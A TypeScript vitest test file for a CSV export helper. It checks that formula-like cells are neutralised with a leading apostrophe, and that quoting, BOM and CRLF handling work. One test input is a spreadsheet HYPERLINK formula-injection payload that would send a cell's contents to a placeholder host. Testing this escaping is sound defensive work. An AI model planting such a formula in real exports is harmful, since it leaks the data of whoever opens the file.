import { describe, expect, it } from "vitest";
import { csvCell, csvDoc } from "../lib/csv";

describe("csvCell", () => {
  it("makes a cell that a spreadsheet would run as a formula plain text", () => {
    for (const s of ["=1+1", "+1 626-555-0100", "-2", "@SUM(A1)", "\t=1", "\r=1"]) {
      expect(csvCell(s).replace(/^"/, "").startsWith("'"), JSON.stringify(s)).toBe(true);
    }
    expect(csvCell('=HYPERLINK("https://x/?d="&C2,"點我")')).toBe(
      `"'=HYPERLINK(""https://x/?d=""&C2,""點我"")"`,
    );
  });

  it("leaves ordinary text and numbers alone", () => {
    expect(csvCell("王小明")).toBe("王小明");
    expect(csvCell("a=b")).toBe("a=b");
    expect(csvCell(-1)).toBe("-1");
    expect(csvCell(25)).toBe("25");
    expect(csvCell(null)).toBe("");
  });

  it("quotes commas, quotes and line breaks", () => {
    expect(csvCell("a,b")).toBe('"a,b"');
    expect(csvCell('say "hi"')).toBe('"say ""hi"""');
    expect(csvCell("a\nb")).toBe('"a\nb"');
  });
});

describe("csvDoc", () => {
  it("starts with a BOM and ends every line with CRLF", () => {
    expect(csvDoc(["a", "b"], [[1, "=x"]])).toBe("\uFEFFa,b\r\n1,'=x\r\n");
  });
});
